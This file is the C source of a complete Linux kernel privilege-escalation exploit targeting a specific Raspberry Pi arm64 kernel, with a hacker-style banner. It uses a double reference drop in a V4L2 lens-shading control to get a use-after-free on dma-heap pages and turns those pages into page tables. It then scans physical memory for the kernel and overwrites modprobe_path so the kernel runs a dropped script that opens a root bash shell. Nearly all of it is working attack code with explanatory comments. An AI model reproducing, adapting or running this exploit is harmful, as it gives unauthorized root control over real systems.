#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <errno.h>
#include <unistd.h>
#include <stdint.h>
#include <signal.h>
#include <setjmp.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <linux/videodev2.h>

#define CID_LS       0x009819e2
#define NBUF         128
#define BUFSZ        16384
#define PAGES_PER_BUF (BUFSZ / 4096)
#define OFF_MODPROBE 0x16b12d0ULL
#define PAIR_OFF     0xEE0000ULL

/* arm64 Image offsets for 6.18.60+rpt-rpi-v8 */

struct ls_params {
    uint32_t enabled, grid_cell_size, grid_width, grid_stride, grid_height;
    int32_t dmabuf;
    uint32_t ref_transform, corner_sampled, gain_format;
};
struct heap_alloc { uint64_t len; uint32_t fd; uint32_t fd_flags; uint64_t heap_flags; };
#define HEAP_ALLOC _IOWR('H', 0x0, struct heap_alloc)

static const char *BANNER =
" _._     _,-'\"\"`-._\n"
"(,-.`._,'(       |\\`-/|\n"
"    `-.-' \\ )-`( , o o)\n"
"          `-    \\`_`\"'-\n"
"      _SiCk // afflicted.sh\n";

static char *big;
static sigjmp_buf jmp_env;
static volatile sig_atomic_t in_probe;
static void bus_handler(int s) { (void)s; if (in_probe) siglongjmp(jmp_env, 1); }
static void tlb_flush(void)
{
    if (!big) return;
    mprotect(big, 128UL << 20, PROT_READ);
    mprotect(big, 128UL << 20, PROT_READ | PROT_WRITE);
}

static int s_ctrl_ls(int fd, int dmabuf_fd)
{
    struct ls_params ls;
    memset(&ls, 0, sizeof ls);
    ls.enabled = 1; ls.grid_width = 1; ls.grid_height = 1;
    ls.grid_stride = 1; ls.grid_cell_size = 16;
    ls.dmabuf = dmabuf_fd;
    struct v4l2_ext_control ec;
    struct v4l2_ext_controls ecs;
    memset(&ec, 0, sizeof ec); memset(&ecs, 0, sizeof ecs);
    ec.id = CID_LS; ec.size = sizeof ls; ec.ptr = &ls;
    ecs.ctrl_class = V4L2_CTRL_CLASS_USER; ecs.count = 1; ecs.controls = &ec;
    return ioctl(fd, VIDIOC_S_EXT_CTRLS, &ecs);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGBUS, bus_handler);
    fputs(BANNER, stdout);

    big = mmap(NULL, 128UL << 20, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (big == MAP_FAILED) { perror("big"); return 1; }

    int vid = open("/dev/video20", O_RDWR);
    int heap = open("/dev/dma_heap/system", O_RDWR);
    if (vid < 0 || heap < 0) { perror("open"); return 1; }

    /* system heap pages are non-contiguous so the vc_sm import always
       fails; map_ls_table() puts on the error path and the caller puts
       again, one ref gone per ioctl */
    static uint8_t *win[NBUF];
    static int dmfd[NBUF];
    for (int i = 0; i < NBUF; i++) {
        struct heap_alloc a;
        memset(&a, 0, sizeof a);
        a.len = BUFSZ; a.fd_flags = O_RDWR;
        if (ioctl(heap, HEAP_ALLOC, &a) < 0) { perror("alloc"); return 1; }
        dmfd[i] = a.fd;
        win[i] = mmap(NULL, BUFSZ, PROT_READ | PROT_WRITE, MAP_SHARED, a.fd, 0);
        if (win[i] == MAP_FAILED) { perror("mmap"); return 1; }
        for (int p = 0; p < PAGES_PER_BUF; p++)
            *(volatile uint64_t *)(win[i] + p * 4096) = 0x57AB0000ULL + i + p;
    }
    for (int i = 0; i < NBUF; i++)
        for (int r = 0; r < 2; r++)
            s_ctrl_ls(vid, dmfd[i]);
    /* f_count starts at 2 (fd + vm_file), two ioctls bring it to 0 and
       __fput frees the pages while we still map them; the heap mmap is
       remap_pfn_range so it never took refs */
    printf("[*] %d pages freed\n", NBUF * PAGES_PER_BUF);

    /* fault in one page per 2MB block so pte_alloc_one pulls the freed
       pages back as l3 tables */
    mprotect(big, 128UL << 20, PROT_READ | PROT_WRITE);
    for (int i = 0; i < 64; i++)
        *(volatile uint64_t *)(big + i * (2UL << 20) + 4096ULL * 5) = 0xABCD0000ULL + i;

    /* find which window page is now a pte table: an entry with user+rw
       bits that maps one of the markers above */
    volatile uint64_t *pt = NULL;
    int ctrl_jslot = -1;
    uint64_t blkbase = 0;
    for (int i = 0; i < NBUF && !pt; i++)
        for (int p = 0; p < PAGES_PER_BUF && !pt; p++) {
            volatile uint64_t *t = (volatile uint64_t *)(win[i] + p * 4096);
            for (int k = 0; k < 512 && !pt; k++) {
                if ((t[k] & 3) != 3) continue;
                for (int bi = 0; bi < 64 && !pt; bi++) {
                    uint64_t blk = ((uint64_t)(uintptr_t)big +
                                    bi * (2UL << 20)) & ~0x1FFFFFULL;
                    uint64_t va = blk + 4096ULL * k;
                    uint64_t v = 0;
                    struct iovec l = { &v, 8 }, r = { (void *)(uintptr_t)va, 8 };
                    if (process_vm_readv(getpid(), &l, 1, &r, 1, 0) != 8) continue;
                    if ((v & 0xffffffffffff0000ULL) == 0xABCD0000ULL &&
                        (v & 0xffff) == (uint64_t)bi) {
                        /* clone the entry into an empty slot and read
                           through it; the marker coming back the same
                           way proves this page backs that block and
                           isn't a stale copy */
                        int q2 = -1;
                        for (int u = 0; u < 512; u++)
                            if (u != k && t[u] == 0) { q2 = u; break; }
                        if (q2 < 0) continue;
                        t[q2] = t[k];
                        uint64_t v2 = 0;
                        struct iovec l2 = { &v2, 8 }, r2 = { (void *)(uintptr_t)(blk + 4096ULL * q2), 8 };
                        if (process_vm_readv(getpid(), &l2, 1, &r2, 1, 0) == 8 &&
                            v2 == v) {
                            pt = t; ctrl_jslot = k; blkbase = blk;
                        } else {
                            t[q2] = 0;
                        }
                    }
                }
            }
        }
    if (!pt) { printf("[-] no control\n"); return 2; }

    uint64_t E = pt[ctrl_jslot];
    uint64_t pfn0 = (E >> 12) & 0x7fffffffULL;
    printf("[*] pte control, PFN %#llx\n", (unsigned long long)pfn0);

    /* walk physical memory by rewriting the pfn field. one fresh slot
       per step so the tlb never serves the old translation; when slots
       run out, mprotect for a range flush. below 0x100 is firmware
       junk, 0xfc000000 up is bcm2711 mmio and reading a forged entry
       there is an SError */
    int used[512];
    memset(used, 0, sizeof used);
    used[ctrl_jslot] = 1;
    uint64_t kbase = 0, reads = 0;
    uint64_t PFN_FLOOR = 0x100, PFN_MMIO = 0xfc000000ULL >> 12;
    int dir = 0;
    uint64_t pfn = pfn0 - 1;

    for (;;) {
        if (dir == 0 && pfn <= PFN_FLOOR) {
            dir = 1; pfn = pfn0 + 1;
        }
        if (dir == 1 && pfn >= PFN_MMIO) break;
        int z = -1;
        for (int q = 0; q < 512; q++)
            if (!used[q] && pt[q] == 0) { z = q; break; }
        if (z < 0) {
            tlb_flush();
            for (int q = 0; q < 512; q++)
                if (q != ctrl_jslot) { pt[q] = 0; used[q] = 0; }
            for (int q = 0; q < 512; q++)
                if (q != ctrl_jslot) { z = q; break; }
            pt[z] = (E & ~0x7fffffff000ULL) | ((pfn0 << 12) & 0x7fffffff000ULL);
            in_probe = 1;
            uint64_t chk = 0;
            if (sigsetjmp(jmp_env, 1) == 0)
                chk = *(volatile uint64_t *)(uintptr_t)(blkbase + 4096ULL * z);
            in_probe = 0;
            if ((chk & 0xffffffffffff0000ULL) != 0xabcd0000ULL) {
                printf("[!] lost control\n");
                return 5;
            }
            pt[z] = 0;
        }
        pt[z] = (E & ~0x7fffffff000ULL) | ((pfn << 12) & 0x7fffffff000ULL);
        used[z] = 1;
        in_probe = 1;
        if (sigsetjmp(jmp_env, 1) == 0) {
            uint64_t v = *(volatile uint64_t *)(uintptr_t)(blkbase + 4096ULL * z);
            reads++;
            /* Image+0xee0000 holds two relocated pointers 0x10 apart,
               low one ends in 532e0. kaslr-free anchor for the kernel
               physical base */
            if ((v >> 40) == 0xffffffULL && (v & 0x1fffffULL) == 0x532e0ULL) {
                uint64_t v2 = *(volatile uint64_t *)(uintptr_t)(blkbase + 4096ULL * z + 8);
                if (v2 - v == 0x10ULL) {
                    uint64_t cand = (pfn << 12) - PAIR_OFF;
                    uint64_t mp_p = (cand + OFF_MODPROBE) >> 12;
                    uint64_t mp_o = (cand + OFF_MODPROBE) & 0xfff;
                    int vz = -1;
                    for (int q = 0; q < 512; q++)
                        if (q != z && !used[q] && pt[q] == 0) { vz = q; break; }
                    if (vz >= 0) {
                        pt[vz] = (E & ~0x7fffffff000ULL) |
                                 ((mp_p << 12) & 0x7fffffff000ULL);
                        in_probe = 1;
                        uint64_t mv = 0;
                        if (sigsetjmp(jmp_env, 1) == 0)
                            mv = *(volatile uint64_t *)(uintptr_t)(blkbase + 4096ULL * vz + mp_o);
                        in_probe = 0;
                        pt[vz] = 0;
                        /* has to still read /sbin/mo before we write */
                        if (mv == 0x6f6d2f6e6962732fULL) {
                            in_probe = 0;
                            kbase = cand;
                            break;
                        }
                    }
                }
            }
        } else { reads++; }
        in_probe = 0;
        pfn += (dir == 0) ? -1 : +1;
    }
    if (!kbase) {
        printf("[!] kernel not found, %llu reads\n", (unsigned long long)reads);
        return 3;
    }
    printf("[*] kernel phys %#llx, %llu reads\n",
           (unsigned long long)kbase, (unsigned long long)reads);

    uint64_t mp_phys = kbase + OFF_MODPROBE;
    int z = -1;
    for (int q = 0; q < 512; q++)
        if (!used[q] && pt[q] == 0) { z = q; break; }
    if (z < 0) {
        tlb_flush();
        for (int q = 0; q < 512; q++)
            if (q != ctrl_jslot) { pt[q] = 0; used[q] = 0; }
        z = (ctrl_jslot == 0) ? 1 : 0;
    }
    pt[z] = (E & ~0x7fffffff000ULL) |
             (((mp_phys >> 12) << 12) & 0x7fffffff000ULL);
    volatile char *mp = (volatile char *)(uintptr_t)(blkbase + 4096ULL * z + (mp_phys & 0xfff));
    mp[0]='/'; mp[1]='t'; mp[2]='m'; mp[3]='p'; mp[4]='/'; mp[5]='x'; mp[6]=0; mp[7]=0;

    /* usermodehelper runs /tmp/x as root; the mv makes it fire once so
       the triggers don't stack shells on the tty */
    char tty[64] = {0};
    if (ttyname_r(0, tty, sizeof tty - 1))
        snprintf(tty, sizeof tty, "/dev/tty");
    char cmd[256];
    snprintf(cmd, sizeof cmd,
             "printf '#!/bin/sh\nmv /tmp/x /tmp/x.used 2>/dev/null\n. /tmp/.rc\n' > /tmp/x; chmod 755 /tmp/x; "
             "printf 'setsid /bin/bash -i <> %s >&0 2>&1\n' > /tmp/.rc",
             tty);
    system(cmd);
    printf("[*] modprobe_path phys %#llx\n", (unsigned long long)mp_phys);

    /* unused family makes the kernel request_module, which runs our path
       as root */
    int fams[] = {4, 5, 9, 11, 12, 13, 16, 23, 32, 35};
    for (unsigned f = 0; f < sizeof fams / sizeof fams[0]; f++) {
        int sf = socket(fams[f], SOCK_STREAM, 0);
        if (sf >= 0) close(sf);
        usleep(200000);
    }
    sleep(3);
    return 0;
}
